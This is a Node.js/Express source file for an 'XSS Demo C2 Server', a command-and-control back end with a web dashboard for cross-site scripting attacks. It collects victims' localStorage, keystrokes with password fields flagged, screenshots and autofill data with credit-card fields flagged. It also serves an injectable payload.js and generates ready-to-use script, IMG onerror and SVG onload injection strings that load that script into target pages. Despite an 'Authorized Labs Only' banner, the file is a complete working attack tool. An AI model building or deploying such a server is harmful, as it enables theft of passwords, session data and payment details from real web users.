/**
 * XSS Demo C2 Server — Node.js/Express
 * npm install express && node server.js
 */

const express = require("express");
const fs      = require("fs");
const path    = require("path");

const app  = express();
const PORT = 3000;

app.use(express.json({ limit: "10mb" }));

// ── In-memory store ──────────────────────────────────────────
const store = {
  storage:    [],
  keylog:     [],
  screenshot: [],
  autofill:   [],
};

function ts() {
  return new Date().toLocaleString("en-GB");
}

// ── CORS ─────────────────────────────────────────────────────
app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin",  "*");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

// ── API ENDPOINTS ────────────────────────────────────────────

app.post("/api/storage", (req, res) => {
  const entry = {
    time:    ts(),
    url:     req.body.url     || "?",
    storage: req.body.storage || {},
  };
  store.storage.push(entry);
  console.log(`[+] localStorage  — ${entry.url}`);
  res.send("ok");
});

app.post("/api/keylog", (req, res) => {
  const entries = req.body.entries || [];
  entries.forEach(e => store.keylog.push(e));
  console.log(`[+] Keylog        — ${entries.length} keys`);
  res.send("ok");
});

app.post("/api/screenshot", (req, res) => {
  const imgData = req.body.image || "";
  const entry = {
    time:  ts(),
    url:   req.body.url || "?",
    image: imgData,
  };
  // save to disk
  if (imgData.includes(",")) {
    const dir = path.join(__dirname, "screenshots");
    if (!fs.existsSync(dir)) fs.mkdirSync(dir);
    const fname = path.join(dir, `${Date.now()}.jpg`);
    const raw = Buffer.from(imgData.split(",")[1], "base64");
    fs.writeFileSync(fname, raw);
    console.log(`[+] Screenshot    — saved ${fname}`);
  }
  store.screenshot.push(entry);
  res.send("ok");
});

app.post("/api/autofill", (req, res) => {
  const entry = {
    time: ts(),
    url:  req.body.url  || "?",
    data: req.body.data || {},
  };
  store.autofill.push(entry);
  console.log(`[+] Autofill      — ${Object.keys(entry.data)}`);
  res.send("ok");
});

app.get("/beacon", (req, res) => res.sendStatus(204));

// data endpoint for panel polling
app.get("/api/data", (req, res) => {
  res.json({
    storage:           store.storage,
    keylog:            store.keylog,
    screenshot:        store.screenshot.map(({ image, ...rest }) => rest),
    screenshot_images: store.screenshot.map(s => s.image),
    autofill:          store.autofill,
    counts: {
      storage:    store.storage.length,
      keylog:     store.keylog.length,
      screenshot: store.screenshot.length,
      autofill:   store.autofill.length,
    },
  });
});

// ── SERVE payload.js ─────────────────────────────────────────
app.get("/payload.js", (req, res) => {
  const file = path.join(__dirname, "payload.js");
  if (!fs.existsSync(file)) {
    return res.status(404).send("// payload.js not found");
  }
  res.setHeader("Content-Type",                  "application/javascript");
  res.setHeader("Access-Control-Allow-Origin",   "*");
  res.send(fs.readFileSync(file, "utf8"));
});

// ── WEB UI ───────────────────────────────────────────────────
app.get("/", (req, res) => {
  res.setHeader("Content-Type", "text/html");
  res.send(HTML);
});

// ── START ─────────────────────────────────────────────────────
app.listen(PORT, "0.0.0.0", () => {
  console.log(`
  ╔══════════════════════════════════════════════╗
  ║   XSS Demo C2 Server — Authorized Labs Only  ║
  ╚══════════════════════════════════════════════╝
  Dashboard  →  http://0.0.0.0:${PORT}
  Payload    →  http://0.0.0.0:${PORT}/payload.js
  `);
});

// ── HTML PANEL ───────────────────────────────────────────────
const HTML = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>XSS Demo — C2 Panel</title>
<style>
  *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
  :root {
    --bg:      #0d0d0d;
    --surface: #141414;
    --border:  #222;
    --accent:  #e8e8e8;
    --muted:   #555;
    --green:   #4ade80;
    --red:     #f87171;
    --yellow:  #fbbf24;
    --blue:    #60a5fa;
    --text:    #c9c9c9;
    --mono:    'JetBrains Mono', 'Fira Code', monospace;
  }
  body { background:var(--bg); color:var(--text); font-family:var(--mono); font-size:13px; min-height:100vh; }
  header { border-bottom:1px solid var(--border); padding:14px 24px; display:flex; align-items:center; gap:12px; position:sticky; top:0; background:var(--bg); z-index:10; }
  header .dot { width:8px; height:8px; border-radius:50%; background:var(--green); animation:pulse 2s infinite; }
  @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.3} }
  header h1 { font-size:13px; color:var(--accent); letter-spacing:0.1em; }
  header .sub { color:var(--muted); font-size:11px; margin-left:auto; }
  .tabs { display:flex; border-bottom:1px solid var(--border); padding:0 24px; }
  .tab { padding:10px 18px; cursor:pointer; color:var(--muted); border-bottom:2px solid transparent; transition:all .15s; font-size:12px; letter-spacing:0.05em; user-select:none; display:flex; align-items:center; gap:7px; }
  .tab:hover { color:var(--accent); }
  .tab.active { color:var(--accent); border-bottom-color:var(--accent); }
  .badge { background:var(--border); color:var(--muted); padding:1px 6px; border-radius:10px; font-size:10px; min-width:18px; text-align:center; }
  .tab.active .badge { background:var(--accent); color:var(--bg); }
  .panel { display:none; padding:20px 24px; }
  .panel.active { display:block; }
  .empty { text-align:center; color:var(--muted); padding:60px 0; font-size:12px; }
  .card { background:var(--surface); border:1px solid var(--border); border-radius:6px; margin-bottom:10px; overflow:hidden; }
  .card-head { padding:8px 14px; border-bottom:1px solid var(--border); display:flex; align-items:center; gap:10px; font-size:11px; }
  .card-head .time { color:var(--yellow); }
  .card-head .url  { color:var(--blue); flex:1; overflow:hidden; text-overflow:ellipsis; white-space:nowrap; }
  .card-body { padding:12px 14px; }
  table { width:100%; border-collapse:collapse; }
  td { padding:4px 8px; vertical-align:top; }
  td:first-child { color:var(--muted); width:160px; white-space:nowrap; }
  td:last-child  { color:var(--accent); word-break:break-all; }
  tr:nth-child(even) td { background:rgba(255,255,255,.02); }
  .keylog-stream { line-height:1.8; word-break:break-all; color:var(--accent); max-height:200px; overflow-y:auto; }
  .k-special { color:var(--yellow); }
  .k-pass    { color:var(--red); }
  .ss-grid { display:grid; grid-template-columns:repeat(auto-fill,minmax(260px,1fr)); gap:12px; }
  .ss-card { background:var(--surface); border:1px solid var(--border); border-radius:6px; overflow:hidden; }
  .ss-card img { width:100%; display:block; cursor:pointer; }
  .ss-card img:hover { opacity:.85; }
  .ss-meta { padding:8px 10px; font-size:11px; color:var(--muted); white-space:nowrap; overflow:hidden; text-overflow:ellipsis; }
  .af-key { color:var(--muted); }
  .af-val { color:var(--green); }
  .af-cc  { color:var(--red); }
  #lb { display:none; position:fixed; inset:0; background:rgba(0,0,0,.92); z-index:100; align-items:center; justify-content:center; }
  #lb.open { display:flex; }
  #lb img { max-width:92vw; max-height:92vh; border:1px solid var(--border); }
  #lb-close { position:absolute; top:20px; right:24px; color:var(--muted); font-size:22px; cursor:pointer; }
  .payload-box { background:var(--surface); border:1px solid var(--border); border-radius:6px; padding:16px; font-size:12px; color:var(--green); white-space:pre-wrap; word-break:break-all; line-height:1.6; }
  .copy-btn { margin-top:10px; background:none; border:1px solid var(--border); color:var(--muted); padding:6px 14px; border-radius:4px; cursor:pointer; font-family:var(--mono); font-size:11px; transition:all .15s; }
  .copy-btn:hover { border-color:var(--accent); color:var(--accent); }
  .label { font-size:11px; color:var(--muted); margin-bottom:8px; letter-spacing:0.05em; }
  .clear-btn { float:right; background:none; border:1px solid #333; color:var(--muted); padding:4px 10px; border-radius:4px; cursor:pointer; font-family:var(--mono); font-size:11px; }
  .clear-btn:hover { border-color:var(--red); color:var(--red); }
</style>
</head>
<body>

<header>
  <div class="dot"></div>
  <h1>XSS C2 — DEMO PANEL</h1>
  <span class="sub" id="last-update">waiting...</span>
</header>

<div class="tabs">
  <div class="tab active" data-tab="storage">localStorage <span class="badge" id="cnt-storage">0</span></div>
  <div class="tab" data-tab="keylog">Keylog <span class="badge" id="cnt-keylog">0</span></div>
  <div class="tab" data-tab="screenshot">Screenshots <span class="badge" id="cnt-screenshot">0</span></div>
  <div class="tab" data-tab="autofill">Autofill <span class="badge" id="cnt-autofill">0</span></div>
  <div class="tab" data-tab="payload">Payload</div>
</div>

<div class="panel active" id="panel-storage">
  <div id="storage-list"><div class="empty">No localStorage data yet</div></div>
</div>
<div class="panel" id="panel-keylog">
  <div id="keylog-list"><div class="empty">No keystrokes yet</div></div>
</div>
<div class="panel" id="panel-screenshot">
  <div class="ss-grid" id="screenshot-list"><div class="empty" style="grid-column:1/-1">No screenshots yet</div></div>
</div>
<div class="panel" id="panel-autofill">
  <div id="autofill-list"><div class="empty">No autofill data yet</div></div>
</div>
<div class="panel" id="panel-payload">
  <div class="label">INJECT THIS INTO THE TARGET PAGE</div>
  <div class="payload-box" id="payload-text"></div>
  <button class="copy-btn" onclick="copyPayload()">Copy payload</button>
  <br><br>
  <div class="label">USAGE OPTIONS</div>
  <div class="card">
    <div class="card-body">
      <table>
        <tr><td>Script tag</td><td id="usage-script"></td></tr>
        <tr><td>IMG onerror</td><td id="usage-img"></td></tr>
        <tr><td>SVG onload</td><td id="usage-svg"></td></tr>
      </table>
    </div>
  </div>
</div>

<div id="lb">
  <span id="lb-close" onclick="closeLb()">✕</span>
  <img id="lb-img" src="">
</div>

<script>
  // tabs
  document.querySelectorAll('.tab').forEach(t => {
    t.addEventListener('click', () => {
      document.querySelectorAll('.tab').forEach(x => x.classList.remove('active'));
      document.querySelectorAll('.panel').forEach(x => x.classList.remove('active'));
      t.classList.add('active');
      document.getElementById('panel-' + t.dataset.tab).classList.add('active');
    });
  });

  const esc = s => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');

  const kvTable = obj => {
    if (!obj || !Object.keys(obj).length) return '<span style="color:#555">empty</span>';
    return '<table>' + Object.entries(obj).map(([k,v]) =>
      '<tr><td>'+esc(k)+'</td><td>'+esc(v)+'</td></tr>'
    ).join('') + '</table>';
  };

  const openLb = src => { document.getElementById('lb-img').src=src; document.getElementById('lb').classList.add('open'); };
  const closeLb = ()  => document.getElementById('lb').classList.remove('open');

  function render(data) {
    document.getElementById('last-update').textContent = 'updated ' + new Date().toLocaleTimeString();

    ['storage','keylog','screenshot','autofill'].forEach(k => {
      document.getElementById('cnt-'+k).textContent = data.counts[k];
    });

    // localStorage
    if (data.storage.length) {
      document.getElementById('storage-list').innerHTML = [...data.storage].reverse().map(s =>
        '<div class="card"><div class="card-head"><span class="time">'+esc(s.time)+'</span><span class="url">'+esc(s.url)+'</span></div><div class="card-body">'+kvTable(s.storage)+'</div></div>'
      ).join('');
    }

    // keylog
    if (data.keylog.length) {
      let groups=[], cur=null;
      data.keylog.forEach(k => {
        if (!cur || cur.url !== k.url) { cur={url:k.url,entries:[]}; groups.push(cur); }
        cur.entries.push(k);
      });
      document.getElementById('keylog-list').innerHTML = [...groups].reverse().map(g => {
        const stream = g.entries.map(e => {
          const cls = e.fieldType==='password' ? 'k-pass' : e.key.startsWith('[') ? 'k-special' : '';
          return '<span class="'+cls+'">'+esc(e.key)+'</span>';
        }).join('');
        const summary = {};
        g.entries.forEach(e => {
          const k = (e.field||'unknown')+'('+( e.fieldType||'?')+')';
          summary[k] = (summary[k]||0)+1;
        });
        const time = g.entries[0].ts ? g.entries[0].ts.replace('T',' ').slice(0,19) : '';
        return '<div class="card"><div class="card-head"><span class="time">'+esc(time)+'</span><span class="url">'+esc(g.url)+'</span></div>'
          +'<div class="card-body"><div class="keylog-stream">'+stream+'</div>'
          +'<div style="margin-top:10px;color:#555;font-size:11px">Fields: '
          +Object.entries(summary).map(([k,v])=>k+' ×'+v).join(' | ')
          +'</div></div></div>';
      }).join('');
    }

    // screenshots
    if (data.screenshot.length) {
      document.getElementById('screenshot-list').innerHTML = data.screenshot_images.map((img,i) => {
        const meta = data.screenshot[i];
        return '<div class="ss-card"><img src="'+img+'" onclick="openLb(\''+img+'\')" title="Click to enlarge"><div class="ss-meta">'+esc(meta.time)+' — '+esc(meta.url)+'</div></div>';
      }).join('');
    }

    // autofill
    if (data.autofill.length) {
      const CC = ['cc-number','cc-csc','cc-exp','cc-name'];
      document.getElementById('autofill-list').innerHTML = [...data.autofill].reverse().map(af => {
        const rows = Object.entries(af.data).map(([k,v]) =>
          '<tr><td class="af-key">'+esc(k)+'</td><td class="'+(CC.includes(k)?'af-cc':'af-val')+'">'+esc(v)+'</td></tr>'
        ).join('');
        return '<div class="card"><div class="card-head"><span class="time">'+esc(af.time)+'</span><span class="url">'+esc(af.url)+'</span></div><div class="card-body"><table>'+rows+'</table></div></div>';
      }).join('');
    }
  }

  function poll() {
    fetch('/api/data').then(r => r.json()).then(render).catch(() => {});
  }
  poll();
  setInterval(poll, 3000);

  // payload tab
  const host       = location.origin;
  const payloadSrc = host + '/payload.js';
  const scriptTag  = '<script src="' + payloadSrc + '"><\\/script>';
  const imgTag     = '<img src=x onerror="var s=document.createElement(\'script\');s.src=\'' + payloadSrc + '\';document.head.appendChild(s)">';
  const svgTag     = '<svg onload="var s=document.createElement(\'script\');s.src=\'' + payloadSrc + '\';document.head.appendChild(s)">';

  document.getElementById('payload-text').textContent   = scriptTag;
  document.getElementById('usage-script').textContent   = scriptTag;
  document.getElementById('usage-img').textContent      = imgTag;
  document.getElementById('usage-svg').textContent      = svgTag;

  function copyPayload() {
    navigator.clipboard.writeText(imgTag).then(() => {
      const b = document.querySelector('.copy-btn');
      b.textContent = 'Copied!';
      setTimeout(() => b.textContent = 'Copy payload', 1500);
    });
  }
</script>
</body>
</html>`;